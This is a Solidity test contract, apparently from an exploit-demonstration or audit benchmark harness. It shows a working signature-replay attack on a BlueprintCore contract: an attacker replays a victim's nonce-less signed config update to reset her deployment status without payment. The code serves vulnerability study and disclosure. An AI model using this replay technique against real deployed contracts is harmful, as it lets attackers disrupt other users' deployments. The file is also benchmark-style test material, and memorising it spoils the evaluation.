// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L14_r1 is ExhibitHarness {
    uint256 constant ALICE_PK = 0xA11CE;
    string constant CFG = "configV1";
    string constant URL = "app.crestal.network";

    address alice;
    address bob;
    bytes32 reqId;
    bytes sigV1;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1); // replaying a signature the victim produced

        alice = vm.addr(ALICE_PK);
        bob = makeAddr("bob");

        _setupProtocol();
        reqId = _aliceCreatesAndWorkerProves();
        _aliceFirstUpdate();

        // register measurements before any further funds move
        _victim(alice);
        _attacker(bob);
        _protocol(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        // Alice's allowance was fully consumed by her single legitimate update
        assertEq(mockToken.allowance(alice, address(blueprint)), 0, "allowance not consumed");

        // Bob replays Alice's earlier signed update while allowance is zero
        bytes memory data = abi.encodeCall(
            BlueprintCore.updateWorkerDeploymentConfigWithSig,
            (address(mockToken), projectId, reqId, CFG, sigV1)
        );
        vm.startPrank(bob);
        bool ok = _bypass("replayUpdateSigZeroAllowance", address(blueprint), data);
        vm.stopPrank();
        assertTrue(ok, "replay reverted: payment precedes status write, no partial state");

        // harmful effect: status reset from GeneratedProof back to Pickup without payment
        (BlueprintCore.Status st,) = blueprint.requestDeploymentStatus(reqId);
        assertEq(uint256(st), 2, "status not reset to Pickup");
        // Alice must not have been charged for the replayed update
        assertEq(mockToken.balanceOf(alice), 10e18, "alice was charged on replay");
    }

    function _setupProtocol() private {
        // admin (deployer) configures payment token and costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1e18);
        mockToken.mint(alice, 10e18);
    }

    function _aliceCreatesAndWorkerProves() private returns (bytes32) {
        vm.startPrank(alice);
        // approve exactly one update cost; create cost is zero
        mockToken.approve(address(blueprint), 1e18);
        blueprint.createAgentWithToken(projectId, "proposal", address(0), "https://server", address(mockToken));
        vm.stopPrank();

        bytes32 rid = blueprint.getLatestDeploymentRequestID(alice);

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, rid);
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, rid, "proof1");
        return rid;
    }

    function _aliceFirstUpdate() private {
        // Alice signs the update config digest (no nonce inside)
        (sigV1,) = generateSignature(projectId, CFG, URL);

        // Alice submits her legitimate (paid) update; status resets to Pickup
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, CFG, sigV1);

        // worker submits a new proof -> status GeneratedProof again
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, reqId, "proof2");

        (BlueprintCore.Status st,) = blueprint.requestDeploymentStatus(reqId);
        assertEq(uint256(st), 5, "pre-attack status not GeneratedProof");
    }
}
